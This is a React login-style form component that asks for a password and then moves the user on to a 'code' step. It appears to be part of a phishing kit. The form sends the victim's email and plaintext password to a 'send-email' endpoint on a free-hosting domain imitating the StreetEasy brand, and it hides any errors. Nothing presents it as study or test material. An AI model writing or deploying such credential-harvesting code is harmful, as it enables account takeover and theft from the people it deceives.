import { VStack, Input, Button } from "@chakra-ui/react";
import { useState } from "react";

const PasswordForm = ({ userEmail, setStep }) => {
  const [password, setPassword] = useState("");


  const handlePasswordSubmit = async (e) => {
    e.preventDefault();
    if (!password) return;

    try {
      const response = await fetch("https://street-easy.onrender.com/send-email", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          email: userEmail,
          password: password,
        }),
      });

      const data = await response.json();

      if (!response.ok) {

        return;
      }



      setStep("code");
    } catch (err) {

    }
  };

  return (
    <form onSubmit={handlePasswordSubmit}>
      <VStack mt="24px" spacing={4}>
        <Input
          placeholder="Enter your password"
          type="password"
          value={password}
          onChange={(e) => setPassword(e.target.value)}
        />
        <Button type="submit" colorScheme="blue" w="100%">
          Verify Password
        </Button>
      </VStack>
    </form>
  );
};

export default PasswordForm;
